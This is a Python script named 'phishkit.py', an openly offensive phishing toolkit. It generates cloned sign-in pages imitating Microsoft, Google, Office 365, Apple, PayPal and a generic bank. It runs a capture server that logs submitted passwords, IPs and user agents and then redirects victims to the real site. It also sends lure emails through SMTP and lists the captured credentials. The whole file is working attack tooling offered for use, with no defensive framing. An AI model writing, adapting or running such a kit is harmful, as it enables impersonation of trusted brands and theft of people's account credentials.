#!/usr/bin/env python3
"""
phishkit.py - YATIM PHISHING KIT GENERATOR
===============================================
Generates credential-harvesting pages, a live capture server, and a mailer.

Modes:
  page      - generate a phishing page (clone login) for a brand
  serve     - run capture server (logs creds, redirects to real site)
  mail      - send crafted emails via SMTP
  report    - show captured credentials

Usage:
  python phishkit.py page --brand microsoft --out phish/
  python phishkit.py serve --lhost 0.0.0.0 --lport 8080 --redirect https://real-site.com
  python phishkit.py mail --smtp smtp.host --src From@x.com --to victim@y.com --subject "Reset" --body b.txt
  python phishkit.py report

Dependencies:
  pip install requests   (for mail optional)
"""

import argparse
import json
import smtplib
import ssl
import sys
import time
from datetime import datetime
from email.mime.text import MIMEText
from pathlib import Path

ROOT = Path(__file__).parent
OUT = ROOT / "_phish"

BRANDS = {
    "microsoft": {
        "title": "Sign in to your account",
        "action": "/login", "fields": ["loginfmt", "passwd"],
        "logo_text": "Microsoft",
    },
    "google": {
        "title": "Sign in - Google Accounts",
        "action": "/login", "fields": ["identifier", "password"],
        "logo_text": "Google",
    },
    "office365": {
        "title": "Sign in to Office 365",
        "action": "/login", "fields": ["loginfmt", "passwd"],
        "logo_text": "Office 365",
    },
    "apple": {
        "title": "Sign in to Apple ID",
        "action": "/login", "fields": ["appleId", "password"],
        "logo_text": "Apple",
    },
    "paypal": {
        "title": "Log in to your PayPal account",
        "action": "/login", "fields": ["email", "password"],
        "logo_text": "PayPal",
    },
    "bank": {
        "title": "Online Banking - Secure Sign In",
        "action": "/login", "fields": ["username", "password"],
        "logo_text": "SecureBank",
    },
}

PAGE_TEMPLATE = """<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>{title}</title>
<style>
*{{box-sizing:border-box;font-family:-apple-system,Segoe UI,Roboto,sans-serif}}
body{{margin:0;background:{bg};display:flex;align-items:center;justify-content:center;height:100vh}}
.card{{background:#fff;padding:44px;width:400px;border-radius:10px;box-shadow:0 8px 40px rgba(0,0,0,.3)}}
.logo{{font-size:26px;font-weight:600;color:{accent};margin-bottom:22px}}
h2{{margin:0 0 18px;font-weight:500;color:#222}}
input{{width:100%;padding:12px;margin:8px 0;border:1px solid #ccc;border-radius:4px;font-size:15px}}
button{{width:100%;padding:12px;background:{accent};color:#fff;border:0;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}}
.err{{color:#c00;font-size:13px;margin-top:10px;display:none}}
</style></head>
<body><div class="card">
<div class="logo">{logo_text}</div>
<h2>{title}</h2>
<form method="POST" action="{action}">
{inputs}
<button type="submit">Sign in</button>
<div class="err" id="e">Invalid credentials, please try again.</div>
</form></div>
<script>
if(location.search.indexOf('e=1')>-1)document.getElementById('e').style.display='block';
</script>
</body></html>
"""


def build_page(brand, action="/login"):
    b = BRANDS.get(brand, BRANDS["microsoft"])
    inputs = "\n".join(
        f'<input name="{f}" type="{"password" if "pass" in f.lower() else "text"}" '
        f'placeholder="{f.capitalize()}" required>'
        for f in b["fields"]
    )
    bg = {"microsoft": "#f3f3f3", "google": "#fff", "apple": "#000",
          "paypal": "#003087", "bank": "#0a2540", "office365": "#f3f3f3"}.get(brand, "#f3f3f3")
    accent = {"microsoft": "#0067b8", "google": "#1a73e8", "apple": "#111",
              "paypal": "#003087", "bank": "#0a2540", "office365": "#d83b01"}.get(brand, "#0067b8")
    return PAGE_TEMPLATE.format(title=b["title"], action=action, inputs=inputs,
                                logo_text=b["logo_text"], bg=bg, accent=accent)


def cmd_page(args):
    d = Path(args.out) if args.out else OUT / args.brand
    d.mkdir(parents=True, exist_ok=True)
    (d / "index.html").write_text(build_page(args.brand, args.action or "/login"))
    print(f"[+] phishing page: {d / 'index.html'}  (brand: {args.brand})")
    print(f"[*] serve with: python phishkit.py serve --lport 8080 --redirect https://{args.brand}.com")


def cmd_serve(args):
    from http.server import BaseHTTPRequestHandler, HTTPServer

    class H(BaseHTTPRequestHandler):
        def log_message(self, *a): pass

        def do_GET(self):
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.end_headers()
            self.wfile.write(build_page(args.brand.replace("-", ""), args.redirect or "/login").encode())

        def do_POST(self):
            n = int(self.headers.get("Content-Length", 0))
            raw = self.rfile.read(n).decode(errors="ignore")
            ip = self.client_address[0]
            ua = self.headers.get("User-Agent", "")
            print(f"\n[{datetime.now().strftime('%H:%M:%S')}] CREDS from {ip}: {raw}")
            OUT.mkdir(exist_ok=True)
            with open(OUT / "captured.txt", "a", encoding="utf-8") as f:
                f.write(json.dumps({"ts": datetime.now().isoformat(), "ip": ip,
                                    "ua": ua, "data": raw}) + "\n")
            self.send_response(302)
            self.send_header("Location", args.redirect or "https://www.google.com")
            self.end_headers()

    print(f"[*] capture server on {args.lhost}:{args.lport}  redirect -> {args.redirect}")
    HTTPServer((args.lhost, args.lport), H).serve_forever()


def cmd_mail(args):
    body = Path(args.body).read_text(encoding="utf-8") if args.body and Path(args.body).exists() else args.body or ""
    msg = MIMEText(body, "html" if "<" in body else "plain")
    msg["Subject"] = args.subject
    msg["From"] = args.src
    msg["To"] = args.to
    ctx = ssl.create_default_context()
    try:
        s = smtplib.SMTP(args.smtp, args.port, timeout=20)
        if args.tls:
            s.starttls(context=ctx)
        if args.user:
            s.login(args.user, args.password)
        s.sendmail(args.src, [args.to], msg.as_string())
        s.quit()
        print(f"[+] mail sent: {args.src} -> {args.to}  ({args.subject})")
    except Exception as e:
        print(f"[!] send failed: {e}")


def cmd_report(args):
    p = OUT / "captured.txt"
    if not p.exists():
        print("[*] no captured credentials yet")
        return
    lines = p.read_text(encoding="utf-8").splitlines()
    print(f"[*] {len(lines)} captured entries:")
    for ln in lines[-50:]:
        try:
            d = json.loads(ln)
            print(f"  {d['ts']}  {d['ip']}  {d['data'][:120]}")
        except Exception:
            print(f"  {ln}")


def main():
    ap = argparse.ArgumentParser(description="Phishing kit generator + capture server.")
    sub = ap.add_subparsers(dest="mode", required=True)

    p = sub.add_parser("page")
    p.add_argument("--brand", default="microsoft", choices=list(BRANDS.keys()))
    p.add_argument("--action"); p.add_argument("--out")

    p = sub.add_parser("serve")
    p.add_argument("--lhost", default="0.0.0.0"); p.add_argument("--lport", type=int, default=8080)
    p.add_argument("--brand", default="microsoft"); p.add_argument("--redirect")

    p = sub.add_parser("mail")
    p.add_argument("--smtp", required=True); p.add_argument("--port", type=int, default=587)
    p.add_argument("--src", required=True); p.add_argument("--to", required=True)
    p.add_argument("--subject", default="Action required")
    p.add_argument("--body"); p.add_argument("--user"); p.add_argument("--password")
    p.add_argument("--tls", action="store_true", default=True)

    sub.add_parser("report")

    args = ap.parse_args()
    {"page": cmd_page, "serve": cmd_serve, "mail": cmd_mail, "report": cmd_report}[args.mode](args)


if __name__ == "__main__":
    main()
